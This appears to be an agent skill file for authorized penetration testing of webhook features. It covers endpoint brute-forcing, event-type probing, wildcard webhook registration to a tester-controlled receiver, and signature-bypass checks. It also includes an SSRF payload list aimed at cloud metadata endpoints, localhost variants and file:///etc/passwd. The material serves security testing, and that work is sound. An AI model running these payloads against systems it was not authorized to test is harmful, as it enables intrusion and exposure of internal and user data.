---
name: webhook-event-enumeration
description: >
  Webhook event type enumeration, subscription endpoint discovery, payload schema
  extraction, delivery retry behavior, webhook signature verification testing, and
  event filtering capabilities. Use when enumerating webhook event types and subscription
  mechanisms.
---

# Webhook Event Enumeration

## Purpose

Discover and map all webhook event types, subscription mechanisms, delivery endpoints,
and payload schemas supported by the target application. Webhooks are outbound HTTP
callbacks that the application fires on specific events. They reveal internal event
architecture, data model structure, authentication mechanisms, and potential SSRF
vectors via webhook URL registration. This skill enumerates the complete webhook surface.

## Prerequisites

- Authorized scope with target application access
- Valid application credentials with webhook management permissions
- curl or httpie for API interaction
- Python 3.8+ with `requests` and `flask` for callback capture
- A publicly accessible server or ngrok/Burp Collaborator for receiving callbacks
- Burp Suite for traffic interception
- jq for JSON parsing
- Understanding of webhook patterns (GitHub, Stripe, Slack style)

## Core Workflow

### Phase 1 -- Webhook Management Endpoint Discovery

Locate the API endpoints used to manage webhook subscriptions.

```bash
# Common webhook management paths
for path in /webhooks /api/webhooks /api/v1/webhooks /api/v1/hooks \
  /hooks /api/hooks /settings/webhooks /admin/webhooks \
  /api/v1/subscriptions /api/subscriptions /developer/webhooks \
  /api/v1/event-subscriptions /api/v1/notifications/webhooks \
  /api/v1/integrations/webhooks /api/v1/callbacks \
  /webhook /api/webhook /api/v1/webhook; do
  for method in GET POST OPTIONS; do
    code=$(curl -s -o /dev/null -w "%{http_code}" -X "$method" "https://TARGET${path}")
    if [ "$code" != "404" ] && [ "$code" != "405" ] && [ "$code" != "000" ]; then
      echo "[${method} ${code}] ${path}"
    fi
  done
done

# Check API documentation for webhook references
for path in /docs /api/docs /swagger.json /openapi.json /api-docs; do
  result=$(curl -s "https://TARGET${path}" | grep -oi "webhook\|hook\|subscription\|callback\|event")
  if [ -n "$result" ]; then
    echo "[DOC] ${path} mentions: $(echo $result | tr '\n' ' ')"
  fi
done

# Check for webhook configuration in settings UI
curl -s https://TARGET/settings | grep -oiE "(webhook|hook|callback|subscription|event)[^\"'<>]*" | sort -u | head -20
```

### Phase 2 -- Event Type Enumeration

Discover all event types that can trigger webhook deliveries.

```bash
# List available events via API
curl -s -H "Authorization: Bearer TOKEN" https://TARGET/api/v1/webhooks/events | jq .
curl -s -H "Authorization: Bearer TOKEN" https://TARGET/api/v1/webhooks/event-types | jq .

# Common event type patterns to test
python3 -c "
import requests, json

target = 'https://TARGET/api/v1/webhooks'
headers = {'Authorization': 'Bearer TOKEN', 'Content-Type': 'application/json'}

# Try to create webhooks with various event types
event_types = [
    # User events
    'user.created', 'user.updated', 'user.deleted', 'user.login', 'user.logout',
    'user.password_changed', 'user.email_verified', 'user.suspended',
    
    # Resource events  
    'order.created', 'order.updated', 'order.completed', 'order.cancelled',
    'payment.created', 'payment.completed', 'payment.failed', 'payment.refunded',
    'invoice.created', 'invoice.paid', 'invoice.overdue',
    'subscription.created', 'subscription.cancelled', 'subscription.renewed',
    
    # System events
    'ping', 'test', 'deployment.created', 'build.completed',
    'alert.triggered', 'error.occurred', 'audit.log',
    
    # Wildcard
    '*', 'all', '**',
    
    # Data events
    'data.created', 'data.updated', 'data.deleted', 'data.exported',
    'file.uploaded', 'file.deleted',
    'comment.created', 'comment.deleted',
    'notification.sent',
]

valid_events = []
for event in event_types:
    payload = {
        'url': 'https://webhook.site/test-uuid',
        'events': [event]
    }
    try:
        r = requests.post(target, json=payload, headers=headers, timeout=10)
        if r.status_code in [200, 201, 202]:
            valid_events.append(event)
            print(f'  [VALID] {event}')
            # Clean up -- delete the webhook
            try:
                hook_id = r.json().get('id')
                if hook_id:
                    requests.delete(f'{target}/{hook_id}', headers=headers, timeout=5)
            except:
                pass
        elif r.status_code == 422 or r.status_code == 400:
            err = r.json().get('error', r.json().get('message', r.text[:80]))
            print(f'  [INVALID] {event}: {err}')
        else:
            print(f'  [{r.status_code}] {event}')
    except Exception as e:
        print(f'  [ERROR] {event}: {e}')

print(f'\nValid events found: {len(valid_events)}')
"
```

### Phase 3 -- Webhook Subscription Analysis

Examine existing webhook subscriptions and their configurations.

```bash
# List existing webhooks
curl -s -H "Authorization: Bearer TOKEN" https://TARGET/api/v1/webhooks | jq .

# Get detailed webhook configuration
python3 -c "
import requests, json

target = 'https://TARGET/api/v1/webhooks'
headers = {'Authorization': 'Bearer TOKEN'}

r = requests.get(target, headers=headers, timeout=10)
webhooks = r.json()

if isinstance(webhooks, list):
    items = webhooks
elif isinstance(webhooks, dict):
    items = webhooks.get('data', webhooks.get('webhooks', webhooks.get('results', [])))
else:
    items = []

for hook in items:
    print(f'=== Webhook: {hook.get(\"id\", \"N/A\")} ===')
    print(f'  URL: {hook.get(\"url\", \"N/A\")}')
    print(f'  Events: {hook.get(\"events\", hook.get(\"event_types\", \"N/A\"))}')
    print(f'  Active: {hook.get(\"active\", hook.get(\"enabled\", \"N/A\"))}')
    print(f'  Created: {hook.get(\"created_at\", hook.get(\"created\", \"N/A\"))}')
    print(f'  Secret: {hook.get(\"secret\", \"N/A\")}')
    print(f'  Content-Type: {hook.get(\"content_type\", \"N/A\")}')
    print()
"

# Check webhook delivery history
curl -s -H "Authorization: Bearer TOKEN" https://TARGET/api/v1/webhooks/HOOK_ID/deliveries | jq .
curl -s -H "Authorization: Bearer TOKEN" https://TARGET/api/v1/webhooks/HOOK_ID/logs | jq .
```

### Phase 4 -- Payload Schema Extraction

Capture and document the payload schema for each event type.

```bash
# Set up a webhook receiver to capture payloads
python3 -c "
from flask import Flask, request, jsonify
import json, datetime

app = Flask(__name__)
received = []

@app.route('/webhook', methods=['POST'])
def webhook():
    data = {
        'timestamp': str(datetime.datetime.now()),
        'method': request.method,
        'headers': dict(request.headers),
        'body': request.get_json(force=True, silent=True) or request.get_data(as_text=True),
        'content_type': request.content_type,
    }
    received.append(data)
    print(f'Received webhook: {json.dumps(data, indent=2, default=str)[:500]}')
    return jsonify({'status': 'ok'}), 200

@app.route('/received', methods=['GET'])
def list_received():
    return jsonify(received)

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=9999)
" &

# Register webhook pointing to our receiver
curl -s -X POST https://TARGET/api/v1/webhooks \
  -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
    "url": "https://YOUR_SERVER:9999/webhook",
    "events": ["*"],
    "content_type": "application/json"
  }'

# Trigger events to capture payloads
# (Perform actions in the application that generate events)

# Alternatively, use Burp Collaborator or webhook.site
echo "Webhook receiver: https://webhook.site/YOUR-UUID"
```

### Phase 5 -- Webhook Signature Verification Testing

Test the webhook signature mechanism for bypass opportunities.

```bash
python3 -c "
import hmac, hashlib, json, requests

# Analyze webhook signature headers from captured deliveries
# Common signature header patterns:
signature_headers = [
    'X-Hub-Signature',        # GitHub (SHA-1)
    'X-Hub-Signature-256',    # GitHub (SHA-256)
    'X-Signature',            # Generic
    'X-Webhook-Signature',    # Generic
    'Stripe-Signature',       # Stripe
    'X-Shopify-Hmac-SHA256',  # Shopify
    'X-Slack-Signature',      # Slack
    'X-GitLab-Token',         # GitLab
    'X-Twilio-Signature',     # Twilio
]

print('=== Webhook Signature Analysis ===')
print('Check captured webhook deliveries for these signature headers:')
for h in signature_headers:
    print(f'  {h}')

# Test signature validation
secret = 'webhook_secret_here'  # From webhook configuration
payload = json.dumps({'test': True}).encode()

# Generate HMAC signatures with different algorithms
for algo in ['sha1', 'sha256', 'sha512', 'md5']:
    sig = hmac.new(secret.encode(), payload, getattr(hashlib, algo)).hexdigest()
    print(f'\n{algo}: {sig}')

# Test if webhook endpoint validates signatures
# Send request without signature
print('\n=== Signature Bypass Tests ===')
target = 'https://TARGET/api/v1/webhooks/test'

# No signature
r = requests.post(target, json={'test': True}, timeout=10)
print(f'No signature: HTTP {r.status_code}')

# Empty signature
r = requests.post(target, json={'test': True},
    headers={'X-Hub-Signature-256': ''}, timeout=10)
print(f'Empty signature: HTTP {r.status_code}')

# Invalid signature
r = requests.post(target, json={'test': True},
    headers={'X-Hub-Signature-256': 'sha256=invalid'}, timeout=10)
print(f'Invalid signature: HTTP {r.status_code}')
"
```

### Phase 6 -- SSRF via Webhook URL Registration

Test webhook URL registration for server-side request forgery.

```bash
python3 -c "
import requests, json

target = 'https://TARGET/api/v1/webhooks'
headers = {'Authorization': 'Bearer TOKEN', 'Content-Type': 'application/json'}

# Test SSRF via webhook URL
ssrf_urls = [
    # Cloud metadata endpoints
    'http://169.254.169.254/latest/meta-data/',
    'http://metadata.google.internal/computeMetadata/v1/',
    'http://169.254.169.254/metadata/v1/',
    
    # Internal services
    'http://localhost:8080/',
    'http://127.0.0.1:8080/',
    'http://[::1]:8080/',
    'http://0.0.0.0:8080/',
    'http://internal-service:8080/',
    
    # DNS rebinding
    'http://spoofed.burpcollaborator.net/',
    
    # File protocol
    'file:///etc/passwd',
    
    # Alternate IP representations
    'http://2130706433/',          # 127.0.0.1 as integer
    'http://0x7f000001/',          # 127.0.0.1 as hex
    'http://017700000001/',        # 127.0.0.1 as octal
    'http://127.1/',               # Short form
]

for url in ssrf_urls:
    payload = {
        'url': url,
        'events': ['ping']
    }
    try:
        r = requests.post(target, json=payload, headers=headers, timeout=10)
        if r.status_code in [200, 201, 202]:
            print(f'  [ACCEPTED] {url}')
            # Clean up
            hook_id = r.json().get('id')
            if hook_id:
                requests.delete(f'{target}/{hook_id}', headers=headers, timeout=5)
        elif r.status_code in [400, 422]:
            err = r.text[:80]
            print(f'  [BLOCKED] {url}: {err}')
        else:
            print(f'  [{r.status_code}] {url}')
    except Exception as e:
        print(f'  [ERROR] {url}: {str(e)[:50]}')
"
```

### Phase 7 -- Delivery Behavior and Retry Analysis

Analyze webhook delivery timing, retry behavior, and failure handling.

```bash
python3 -c "
import requests, json

target = 'https://TARGET/api/v1/webhooks'
headers = {'Authorization': 'Bearer TOKEN'}

# Check delivery history for retry patterns
print('=== Delivery History Analysis ===')

# Get webhook deliveries
r = requests.get(f'{target}/HOOK_ID/deliveries', headers=headers, timeout=10)
try:
    deliveries = r.json()
    if isinstance(deliveries, list):
        items = deliveries
    else:
        items = deliveries.get('data', deliveries.get('deliveries', []))
    
    for d in items[:10]:
        print(f'  ID: {d.get(\"id\", \"N/A\")}')
        print(f'  Event: {d.get(\"event\", d.get(\"type\", \"N/A\"))}')
        print(f'  Status: {d.get(\"status\", d.get(\"response_status\", \"N/A\"))}')
        print(f'  Timestamp: {d.get(\"created_at\", d.get(\"timestamp\", \"N/A\"))}')
        print(f'  Duration: {d.get(\"duration\", d.get(\"response_time\", \"N/A\"))}ms')
        print(f'  Retries: {d.get(\"retries\", d.get(\"attempt\", \"N/A\"))}')
        print()
except:
    print(f'  Response: {r.text[:200]}')

# Test retry behavior
print('=== Retry Configuration ===')
# Check webhook settings for retry configuration
r = requests.get(f'{target}/HOOK_ID', headers=headers, timeout=10)
try:
    hook = r.json()
    print(f'  Max retries: {hook.get(\"max_retries\", \"N/A\")}')
    print(f'  Retry interval: {hook.get(\"retry_interval\", \"N/A\")}')
    print(f'  Timeout: {hook.get(\"timeout\", \"N/A\")}')
    print(f'  Backoff: {hook.get(\"backoff\", \"N/A\")}')
except:
    pass

# Test ping/test functionality
for path in [f'{target}/HOOK_ID/ping', f'{target}/HOOK_ID/test',
             f'{target}/test', f'{target}/ping']:
    r = requests.post(path, headers=headers, timeout=10)
    if r.status_code in [200, 201, 202]:
        print(f'  Test endpoint: {path} -> {r.status_code}')
        print(f'  Response: {r.text[:100]}')
"

# Check for webhook event replay
curl -s -X POST -H "Authorization: Bearer TOKEN" \
  "https://TARGET/api/v1/webhooks/HOOK_ID/deliveries/DELIVERY_ID/retry"
```

## Quick Reference

| Task | Command |
|------|---------|
| List webhooks | `curl -s -H "Auth: Bearer T" TARGET/api/v1/webhooks \| jq .` |
| List event types | `curl -s -H "Auth: Bearer T" TARGET/api/v1/webhooks/events` |
| Create webhook | `curl -s -X POST -d '{"url":"...","events":["*"]}' TARGET/api/v1/webhooks` |
| Delivery history | `curl -s -H "Auth: Bearer T" TARGET/api/v1/webhooks/ID/deliveries` |
| Test ping | `curl -s -X POST -H "Auth: Bearer T" TARGET/api/v1/webhooks/ID/ping` |
| Signature check | `grep -i "signature\|hmac\|x-hub" captured-headers.txt` |
| SSRF test | `Register webhook URL as http://169.254.169.254/` |
| Retry test | `Register URL to non-responsive server, observe retry behavior` |

## Constraints

- Only test webhook functionality within authorized scope
- SSRF testing via webhooks requires explicit authorization
- Clean up all test webhook subscriptions after enumeration
- Webhook callbacks go to external servers -- ensure your receiver is secure
- Do not capture or store webhook payloads containing real user data
- Document all event types, payload schemas, and signature mechanisms
- Report any SSRF vectors found via webhook registration immediately
- Respect webhook rate limits and delivery quotas
